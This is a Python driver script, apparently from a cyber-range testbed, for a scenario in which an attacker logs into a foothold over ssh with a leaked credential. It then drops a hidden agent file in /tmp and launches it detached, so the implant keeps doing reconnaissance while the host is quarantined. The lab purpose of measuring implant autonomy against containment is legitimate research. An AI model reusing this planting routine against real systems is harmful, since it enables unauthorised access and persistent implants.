"""Real-terrain scenario R7 — the autonomous implant under intermittent command (ARM-91, ADR-028).

The driver, run from the attacker's machine: it lands on the foothold with a handed credential
(`leak: weak_account`, as the spy does), plants the on-host agent (`foothold_agent.py`) and
launches it detached, then lets go. The agent now runs *on* the foothold, beyond the tether.

Then the général cuts the foothold off and later releases it (driven by the bench as the
command loop, ARM-87/88). While it is cut off the agent keeps doing its local reconnaissance;
the autonomy measure (bench/autonomy.py) reads its journal to see how much of the blackout it
kept operating. This driver only plants and launches — the cut, the wait and the collection are
the bench's, because the operator cannot reach a quarantined foothold.

Nothing here is simulated: the login is real ssh, the agent is a real process on the real
workstation, and the blackout is the real guard quarantining the host.
"""

from realkit import launch, parse_args, put, record, ssh_login_works

from topology import PORTS

VALID = "T1078"  # Valid Accounts: the implant is handed a working credential, it does not guess
AGENT_SRC = "/attacker/foothold_agent.py"
AGENT_DST = "/tmp/.agent.py"
JOURNAL = "/tmp/.implant.jsonl"
STOP_FILE = "/tmp/.implant.stop"
REF_HOST = "ws1"  # a live office host: it answers until the général cuts this foothold off


def plant(host, user, password, *, cycles, interval, tethered=False):
    """Land, drop the agent on the foothold, launch it detached. Returns whether it runs. A
    `tethered` implant goes dormant while cut off; the default autonomous one keeps working."""
    if not ssh_login_works(host, user, password):
        record("initial_access", False, VALID, action="login", target=host, user=user)
        return False
    record("initial_access", True, VALID, action="login", target=host, user=user)
    with open(AGENT_SRC, encoding="utf-8") as fh:
        put(host, user, password, AGENT_DST, fh.read())
    command = (
        f"python3 {AGENT_DST} --out {JOURNAL} --ref-host {REF_HOST} --ref-port {PORTS['auth']} "
        f"--cycles {cycles} --interval {interval} --stop-file {STOP_FILE}"
    )
    if tethered:
        command += " --tethered"
    return launch(host, user, password, command)


if __name__ == "__main__":
    args, _ = parse_args("--host", "--user", "--password", "--cycles", "--interval", "--tethered")
    ok = plant(
        args.host,
        args.user,
        args.password,
        cycles=int(args.cycles),
        interval=float(args.interval),
        tethered=args.tethered == "1",
    )
    print("planted" if ok else "failed to plant")
